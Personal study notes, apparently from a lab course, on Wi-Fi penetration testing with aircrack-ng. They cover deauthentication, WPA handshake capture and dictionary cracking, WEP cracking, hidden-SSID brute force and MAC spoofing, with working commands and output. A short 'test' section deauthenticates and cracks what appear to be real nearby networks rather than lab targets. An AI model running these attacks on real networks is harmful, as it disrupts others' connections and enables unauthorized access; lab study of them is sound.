# Wi-Fi Penetration Testing Basics


Links utiles:

    https://github.com/morrownr/USB-WiFi

    https://www.amazon.com/alfa-awus036nh-802-11g-wireless-long-range/dp/b003yifhjy


# cli programs

## Install Aircrack

```bash
sudo apt update && sudo apt upgrade -y

sudo apt install -y build-essential g++ make libssl-dev libpcap-dev libnl-3-dev libnl-genl-3-dev zlib1g-dev libhwloc-dev libpcre2-dev libsqlite3-dev ethtool rfkill

sudo apt install -y libssl-dev libpcap-dev libnl-3-dev libnl-genl-3-dev zlib1g-dev libhwloc-dev libpcre2-dev sqlite3 libsqlite3-dev

sudo apt install git autoconf automake libtool shtool pkg-config 

git clone https://github.com/aircrack-ng/aircrack-ng

cd aircrack-ng
autoreconf -i
./configure --with-experimental
make
sudo make install
ldconfig
```



## Wavemon
`sudo wavemon`

## nmtui: network manager terminal user interface

```
nmtui
# en activate a connection, muestra las redes
```

## iw dev

```
sudo iw dev wlp0s20f3 scan | grep SSID
```



## Kismet




## Install xfreerdp
```bash
sudo apt update
sudo apt install freerdp3-x11 -y



# xfreerdp /u:usuario /v:192.168.1.50 /size:1920x1080
# xfreerdp /u:usuario /v:192.168.1.50 /f          # pantalla completa
# xfreerdp /u:usuario /v:192.168.1.50 /multimon    # varios monitores
# xfreerdp /u:usuario /v:192.168.1.50 /dynamic-resolution  # ajusta resolución al redimensionar
```

# Commands 

## airmonitor, airmon-ng, iw, nmcli

### airmon_check.sh

```bash
# ver la interfaz wireless
sudo airmon-ng

echo "[+] Start wlan monitor:"
# sudo airmon-ng start wlan0

echo "[+] Con iw dev vemos la configuracion monitor"
iw dev

echo "[+] Con ,<sudo airmon-ng check>, vemos que procesos pueden interferir en monitor o cambiarlo a managed automaticamente"
sudo airmon-ng check

echo "[+] Con <sudo airmon-ng check kill>, termina los procesos que pueden interferir en monitor"
echo "[+] Para iniciar airmon en un canal especifico <sudo airmon-ng start wlan0 11>"

echo "[+] Detener modo monitor con <sudo airmon-ng stop wlan0mon>"
```

### iw_commands.sh

```bash

clear 

iw list

iw list | grep -A15 "Supported interface modes"

interface_name=$(iw dev | grep Interface | awk '{print $2}')

echo -e "\n[+] Interface: $interface_name\n"
# ifconfig = Version antigua
# ip link = version moderna
#
echo -e "\n[+] Show all interfaces\n"
ip -br link
sleep 1

#echo -e "\n[+] Show MAC address\n"
#ip link show

echo -e "\n[+] Wireless interface\n"
iw dev | grep wl
echo -e "[+] WI-FI name"
iw dev | grep Interface


echo -e "\n[+] Ip address (ip -br addr) \n"
ip -br addr

echo -e "\n[+] Turn off the interface:  \n"
sudo ip link set $interface_name down
sleep 2
echo -e "\n[+] It's off: \n"
ip -br addr | grep $interface_name
echo -e "\n[+] Turn on the interface:  \n"
sudo ip link set $interface_name up
sleep 2
echo -e "\n[+] It's on:  \n"
ip -br addr | grep $interface_name

echo -e "\n[+] Actual interface mode:\n"
iw dev $interface_name info | grep "type"

# sudo ifconfig $interface_name down
# sudo ifconfig $interface_name up

# sudo iw $interface_name info


#echo -e "\n[+] Change to 'Monitor'"
#sudo ip link set $interface_name down
#sleep 1
#sudo iw dev $interface_name set type monitor
#sleep 1
#sudo ip link set $interface_name up
#sleep 1
#iw dev $interface_name info | grep "type"



echo -e "\n[+] Change to 'Managed'"

sudo ip link set $interface_name down
sleep 1
sudo iw dev $interface_name set type managed
sleep 1
sudo ip link set $interface_name up
sleep 2
iw dev $interface_name info | grep "type"

echo -e "\n[+] Conmected to"
iw dev $interface_name link | grep "SSID:"
sleep 1
echo -e "\n[+] Available network"
sudo iw dev $interface_name scan | grep "SSID:"


# avisa de Starlink
```bash
while true; do sudo iw dev wlp0s20f3 scan 2>/dev/null | grep -q "STARLINK" && for i in 1 2 3; do play -nq synth 0.15 sine 1000 vol 0.3; sleep 0.1; done; sleep 120; done
```

# ip: gestiona interfaces, direcciones IP y rutas.
# iw: gestiona aspectos específicos del hardware y las interfaces Wi-Fi, incluidos sus modos.
# nmcli: gestiona conexiones, autenticación Wi-Fi, contraseñas y NetworkManager.

### list_wifi.sh

```
# list_wifi.sh 
#   grep 'Cell\|Quality\|ESSID\|IEEE'
#sudo iw dev wlp0s20f3 scan | grep -E 'BSS |signal:|SSID:|WPA:|RSN:'
sudo iw dev wlp0s20f3 scan | grep -E 'BSS |signal:|SSID:|WPA:|Local Maximum Transmit Power|Manufacturer:|Model:|Device name:'
```
```

#nmcli dev wifi list
```

## Network manager cli: nmcli
nmcli_command_list.sh
```bash

clear
echo -e "\n\t[+] Network Manager CLI: nmcli\n"

echo -e "\n[+] Device Info\n"
echo "Use: <nmcli device show>"
nmcli device show

echo -e "\n[+] General status\n"
nmcli general status

echo -e "\n[+] Device status\n"
nmcli device status

echo -e "\n[+] Saved connections\n"
nmcli connection show

echo -e "\n[+] Active connection\n"
nmcli connection show --active

echo -e "\n[+] Connection status\n"
nmcli radio wifi

echo -e "\n[+] Connection & disconnection\n"

echo "Use <sudo nmcli device disconnect wlp0s20f3>"

echo "Use <sudo nmcli device connect wlp0s20f3>"
# 
# sudo nmcli device disconnect wlp0s20f3
# sleep 2
# sudo nmcli device connect wlp0s20f3

echo -e "\n[+] Wifi List\n"
echo "Use <nmcli device wifi list>"

echo -e "\n[+] Rescan Wifi List\n"
echo "Use <sudo nmcli device wifi rescan>"


echo -e "\n\t[+] Consultar información de conexión"
echo -e "\n[+]Consultar IP:"

nmcli -g IP4.ADDRESS device show wlp0s20f3

echo -e "\n[+] Consultar puerta de enlace: "
nmcli -g IP4.GATEWAY device show wlp0s20f3

echo -e "\n[+] Consultar DNS"
nmcli -g IP4.DNS device show wlp0s20f3

###### NOTAS
# wlp0s20f3mon
# GUEST-FASTWEB-XL3YU6
# sudo nmcli device wifi connect "GUEST-FASTWEB-XL3YU6"
# -----------------------------



## Red protegida WPA/WPA2
## sudo nmcli device wifi connect "Local-Wifi"

## Conectarse utilizando una MAC/BSSID concreta
## sudo nmcli device wifi connect "FASTWEB" password "contraseña" bssid AA:BB:CC:DD:EE:FF

## Utilizar una interfaz concreta
## sudo nmcli device wifi connect "FASTWEB" password "contraseña" ifname wlp0s20f3


## 5. Desconectar y reconectar
## sudo nmcli device disconnect wlp0s20f3
## sudo nmcli device connect wlp0s20f3

## Desactivar y activar la interfaz:
## sudo nmcli device down wlp0s20f3
## sudo nmcli device up wlp0s20f3
## nmcli connection show

## Mostrar detalles:
## nmcli connection show FASTWEB

## Eliminar una conexión guardada:
## sudo nmcli connection delete FASTWEB

 
## Cambiar el nombre de una conexión:
## sudo nmcli connection modify FASTWEB connection.id Mi-Wifi
 
## Evitar que se conecte automáticamente:
## sudo nmcli connection modify FASTWEB connection.autoconnect 

## Activar conexión automática:
## sudo nmcli connection modify FASTWEB connection.autoconnect yes

## 8. Gestionar NetworkManager
## Consultar estado:
## sudo systemctl status NetworkManager

## Reiniciar NetworkManager:
## sudo systemctl restart NetworkManager

## Iniciar:
## sudo systemctl start NetworkManager

## Detener:
## sudo systemctl stop NetworkManager


## Activar al arrancar:
## sudo systemctl enable NetworkManager
 
## # apagar y encender
## # nmcli radio wifi on
## # nmcli radio wifi off
```

## capabilities : my interface iw

capabilities.sh
```bash
 
echo -e "[+] Ciphers (Cifrados):\n"  
iw list | grep WEP

echo -e "[+] Frecuencias:\n"  
iw list | grep "MHz "

echo -e "[+] Peering:\n"  
iw list | grep "P2P"

echo -e "[+] SAE aka WPA3 Autentication:\n"  
iw list | grep "SAE"

```

##  Wi-Fi more power

wifi_power.sh 
```

#!/bin/bash

IFACE="wlp0s20f3"
POWER=2500

sudo ip link set "$IFACE" down

sudo iw dev "$IFACE" set txpower fixed "$POWER"

sudo ip link set "$IFACE" up

iw dev "$IFACE" info

echo "[+] Txpower:"

iw dev "$IFACE" info | grep txpower

```


# Airmon-ng

	Airmon-ng	Airmon-ng can enable and disable monitor mode on wireless interfaces.
	Airodump-ng	Airodump-ng can capture raw 802.11 frames.
	Airgraph-ng	Airgraph-ng can be used to create graphs of wireless networks using the CSV files generated by Airodump-ng.
	Aireplay-ng	Aireplay-ng can generate wireless traffic.
	Airdecap-ng	Airdecap-ng can decrypt WEP, WPA PSK, or WPA2 PSK capture files.
	Aircrack-ng	Aircrack-ng can crack WEP and WPA/WPA2 networks that use pre-shared keys or PMKID.

## Monitor mode

Starting monitor mode
```bash
# sudo airmon-ng
# sudo airmon-ng start wlan0

iwconfig
id dev
```

 Checking for interfering processes
```
# verifica que procesos pueden interferir
sudo airmon-ng check

# Termina los procesos que interfieren
sudo airmon-ng check kill

```
 Starting monitor mode on a specific channel
```
sudo airmon-ng start wlan0 11
```


Stopping monitor mode

```

sudo airmon-ng stop wlan0mon

# verifica con

iwconfig
iw dev

```

# Airodump-ng

```
BSSID	Shows the MAC address of the access points
PWR     Shows the "power" of the network. The higher the number, the better the signal strength.
Beacons	Shows the number of announcement packets sent by the network.
#Data	Shows the number of captured data packets.
#/s	    Shows the number of data packets captured in the past ten seconds.
CH	    Shows the "Channel" the network runs on.
MB	    Shows the maximum speed supported by the network.
ENC	    Shows the encryption method used by the network.
CIPHER	Shows the cipher used by the network.
AUTH	Shows the authentication used by the network.
ESSID	Shows the name of the network.
STATION	Shows the MAC address of the client connected to the network.
RATE	Shows the data transfer rate between the client and the access point.
LOST	Shows the number of data packets lost.
Packets	Shows the number of data packets sent by the client.
Notes	Shows additional information about the client, such as captured EAPOL or PMKID.
PROBES	Shows the list of networks the client is probing for.
```

## Metodologia
```
sudo airmon-ng start wlan0

iwconfig
iw dev
# Escanea todos los canales
sudo airodump-ng wlan0mon

```
Scanning Specific Channels or a Single Channel


```
sudo airodump-ng -c 11 wlan0mon

```

## Scanning 5 GHz Wi-Fi bands

The supported bands are a, b, and g.

- `a` uses 5 GHz
- `b` uses 2.4 GHz
- `g` uses 2.4 GHz


```
#escanea la banda a 5GHz
sudo airodump-ng wlan0mon --band a

# Escanea las bandas abg
airodump-ng --band abg wlan0mon

```

## Saving the output to a file

`airodump-ng wlan0mon --write HTB`
generate the following files in the current directory.

- HTB-01.cap
- HTB-01.csv
- HTB-01.kismet.csv
- HTB-01.kismet.netxml
- HTB-01.log.csv

```
sudo airodump-ng wlan0mon -w HTB
```




# Airgraph-ng


## Clients to Access Point Relationship Graph

- Gráfico de relación entre clientes y AP: este gráfico ilustra las conexiones entre clientes inalámbricos y puntos de acceso, proporcionando información sobre la topología de la red y las interacciones entre dispositivos.
- Gráfico de sonda de clientes: este gráfico muestra las redes sondeadas por clientes inalámbricos, ofreciendo una representación visual de las redes escaneadas y a las que potencialmente acceden estos dispositivos.

```
sudo airgraph-ng -i HTB-01.csv -g CAPR -o HTB_CAPR.png
sudo airgraph-ng -i 4g_dump-01.csv -g CAPR -o 4g_redes.png

```

```
sudo airgraph-ng -i HTB-01.csv -g CAPR -o HTB_CAPR.png
```

## Common Probe Graph

```
sudo airgraph-ng -i HTB-01.csv -g CPG -o HTB_CPG.png
```

### HTB  waktrough




sudo airgraph-ng -i /opt/data.csv -g CPG -o HTB_CPG.png


# Aireplay-ng
https://www.aircrack-ng.org/doku.php?id=aireplay-ng
### Testing for Packet Injection
Podemos enviar paquetes de información para des autenticar un cliente conectado a la red

Necesitamos verificar si nuestra red puede inyectar datos en el access point
```

sudo airmon-ng start wlan0 11



# Monitor en canal 1
sudo iw dev wlan0mon set channel 1

# Ejecutamos el test
sudo aireplay-ng --test wlan0mon

```
### Using Aireplay-ng to perform Deauthentication


```bash
# hacemos un volcado

sudo airodump-ng wlan0mon

# vemos los wifi disponibles y desutenticamos

#                     -a = access          -c client
sudo aireplay-ng -0 5 -a 00:14:6C:7A:41:81 -c 00:0F:B5:32:31:31 wlan0mon
```


- `-0` means deauthentication
- `5` is the number of deauths to send (you can send multiple if you wish); `0` means send them continuously
- `-a 00:14:6C:7A:41:81` is the MAC address of the access point
- `-c 00:0F:B5:32:31:31` is the MAC address of the client to deauthenticate; if this is omitted then all clients are deauthenticated
- `wlan0mon` is the interface name


```
sudo airodump-ng wlan0mon
```

volvemos a mirar cuando se vuelve a conectar

we can see that after sending the deauthentication packet, the client disconnects and then reconnects. This is evidenced by the increase in `Lost` packets and `Frames` count.

Desautenticamos y miramos el handshake, lo descargamos en un file.pcap

 a four-way handshake would be captured by airodump-ng, as shown in the output. By using the -w option in airodump-ng, we can save the captured WPA handshake into a .pcap file. This file can then be used with tools like aircrack-ng to crack the pre-shared key (PSK). We will cover aircrack-ng and the process of cracking PSKs in the upcoming aircrack-ng section.


# Airdecap-ng


Quitando los encabezados del file unencrypted capture:

To remove the wireless headers from the capture file using Airdecap-ng, we can use the following command:
```bash
# usamos la mac del AP access point y el file de captura
sudo airdecap-ng -b A2:D2:3D:EA:21:B1 decrypt.cap 

# aparece el file decrypt-dec.cap

hay que abrir el file y mirarlo con wireshark
hay una operacion POST en la lista
ahi dentro tiene user y password

-> es necesario aprender wireshark. urgente

```


# Aircrack-ng

Benchmark de velocidad: passwords por segundo

aircrack-ng -S




# Cracking WEP

Aircrack-ng is capable of recovering the WEP key once a sufficient number of encrypted packets have been captured using Airodump-ng. It is possible to save only the captured IVs (Initialization Vectors) using the --ivs option in Airodump-ng. Once enough IVs are captured, we can utilize the -K option in Aircrack-ng, which invokes the Korek WEP cracking method to crack the WEP key.



It is possible to save only the captured IVs (Initialization Vectors) using the --ivs option in Airodump-ng. 

hay que crear el ivs con airodump-ng
`aircrack-ng -K HTB.ivs` 

```bash
sudo airodump-ng wlan0mon -w captura --channel 1 --bssid D8:D6:3D:EB:29:D5

sudo airodump-ng wlan0mon -w captura --channel 1 --ivs --bssid D8:D6:3D:EB:29:D5

```


```bash
sudo airodump-ng wlan0mon -w captura -c 1 --bssid D8:D6:3D:EB:29:D5
```

```
09:46:41  Created capture file "captura-02.cap".


 CH  1 ][ Elapsed: 3 mins ][ 2026-12-14 09:50 ][ WPA handshake: D8:D6:3D:EB:29:D5 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 D8:D6:3D:EB:29:D5  -47 100     2175       16    0   1   54   WPA2 CCMP   PSK  HTB                           

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 D8:D6:3D:EB:29:D5  02:00:00:00:02:00  -29    1 - 1      0      283  EAPOL  HTB   
```
miesntras estoy capturando deautentico con otra terminal el cliente del ap


```bash
sudo aireplay-ng -0 1 -a D8:D6:3D:EB:29:D5 -c 02:00:00:00:02:00 wlan0mon



#      wlp0s20f3mon
```
ahi veo el handshake !!!!
` WPA handshake: D8:D6:3D:EB:29:D5 `
con el handshake puedo probar ataque de diccionario para necontrar la clave


--- 
## test
sudo airodump-ng wlp0s20f3mon -w 1547 -c 6 --bssid 6E:D7:9A:D1:05:7D #mocellinguest
sudo aireplay-ng -0 1 -a 80:3F:5D:6B:77:B9 -c F0:22:1D:8D:13:FC wlp0s20f3mon # ingresso
80:3F:5D:6B:77:B9  F0:22:1D:8D:13:FC   ingrrsso                                                                     

aircrack-ng -w rockyou.txt -b 80:3F:5D:6B:77:B9 1530-01.cap

--- 


```
aircrack-ng -w /opt/wordlist.txt -b D8:D6:3D:EB:29:D5 captura-02.cap
Reading packets, please wait...
Opening captura-02.cap
Read 559 packets.

1 potential targets



                               Aircrack-ng 1.6 

      [00:00:00] 107/10303727 keys tested (329.78 k/s) 

      Time left: 8 hours, 40 minutes, 43 seconds                 0.00%

                           KEY FOUND! [ minecraft ]

```


---
conectamos al wifi oculto con la password
opcion 1
```

nmcli connection add type wifi ifname wlan0 con-name htb ssid HTB \
  wifi-sec.key-mgmt wpa-psk wifi-sec.psk minecraft
```

```bash

nmcli device wifi connect D8:D6:3D:EB:29:D5 password minecraft ifname wlan0
```

---

teniendo el pcap se puede craquear la clave wpa




`aircrack-ng HTB.pcap -w /opt/wordlist.txt`


## aircrack instrucciones:


aircrack-ng captura-03-01.ivs




---------------



   #  

# Finding Hidden SSIDs





```
sudo airmon-ng start wlan0

sudo airodump-ng -c 1 wlan0mon




```


### Detecting Hidden SSID using Deauth


`sudo aireplay-ng -0 10 -a B2:C1:3D:3B:2B:A1 -c 02:00:00:00:02:00 wlan0mon`


`mdk3 <interface> <test mode> [test_ options]`

The p test mode argument in mdk3 stands for Basic probing and ESSID Bruteforce mode. It offers the following options:
Option	Description
-e	Specify the SSID for probing.
-f	Read lines from a file for brute-forcing hidden SSIDs.
-t	Set the MAC address of the target AP.
-s	Set the speed (Default: unlimited, in Bruteforce mode: 300).
-b	Use full brute-force mode (recommended for short SSIDs only). This switch is used to show its help screen

bruteforce con letras
```bash
sudo mdk3 wlan0mon p -b u -c 1 -t A2:FF:31:2C:B1:C4
```

bruteforce con diccionario
```bash
sudo mdk3 wlan0mon p -f /opt/wordlist.txt -t D2:A3:32:13:29:D5
```

```bash
sudo mdk3 wlan0mon p -f /opt/wordlist.txt -t d2:a3:32:1b:29:d5

```


 
```bash        

airodump-ng --band abg wlan0mon

```

# MAC address SPOOFING

## Bypassing Mac Filtering

la red no reconoce nuestro MAC y no nos deja loguearnos


vemos los AP activos  y los clientes

`sudo airodump-ng wlan0mon`

La red que nos interesa es la 5G , usamos flag --band a


`sudo airodump-ng wlan0mon --band a`


elegimos uno de los MAC address de los clientes para suplantar el nuestro

salimos de modo monitor
sudo airmon-ng stop wlan0mon

vemos nuestro MAC con el comando macchanger

`sudo macchanger wlan0`

Current MAC:   00:c0:ca:98:3e:e0 (ALFA, INC.)
Permanent MAC: 00:c0:ca:98:3e:e0 (ALFA, INC.)

desabilitamos la interface
`sudo ifconfig wlan0 down`

## Cambiamos la direccion MAC
 `sudo macchanger wlan0 -m 3E:48:72:B7:62:2A`
 sudo macchanger wlan0 -m 0A:EB:63:DC:19:43

Current MAC:   00:c0:ca:98:3e:e0 (ALFA, INC.)
Permanent MAC: 00:c0:ca:98:3e:e0 (ALFA, INC.)
New MAC:       3e:48:72:b7:62:2a (unknown)
 
 habilitamos la interface
 sudo ifconfig wlan0 up
 verificamos si el nuevo mac esta habilitado
 ifconfig wlan0
 
 
wlan0: flags=4099<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        ether 3e:48:72:b7:62:2a  txqueuelen 1000  (Ethernet)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 0  bytes 0 (0.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
 
 
 con ifconfig verificamos el ip
 
 ifconfig

wlan0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 192.168.2.73  netmask 255.255.255.0  broadcast 192.168.0.255
        ether 2e:87:ba:cf:b7:53  txqueuelen 1000  (Ethernet)
        RX packets 565  bytes 204264 (199.4 KiB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 32  bytes 4930 (4.8 KiB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
 
---


# Aircrack

https://node-security.com/posts/getting-started-with-airmon-ng/

# hashcat

https://node-security.com/posts/cracking-wpa2-with-hashcat/
 
# weekpass.com


https://weakpass.com/wordlists/all_in_one.txt


https://github.com/philipperemy/3.7-billion-passwords-tools
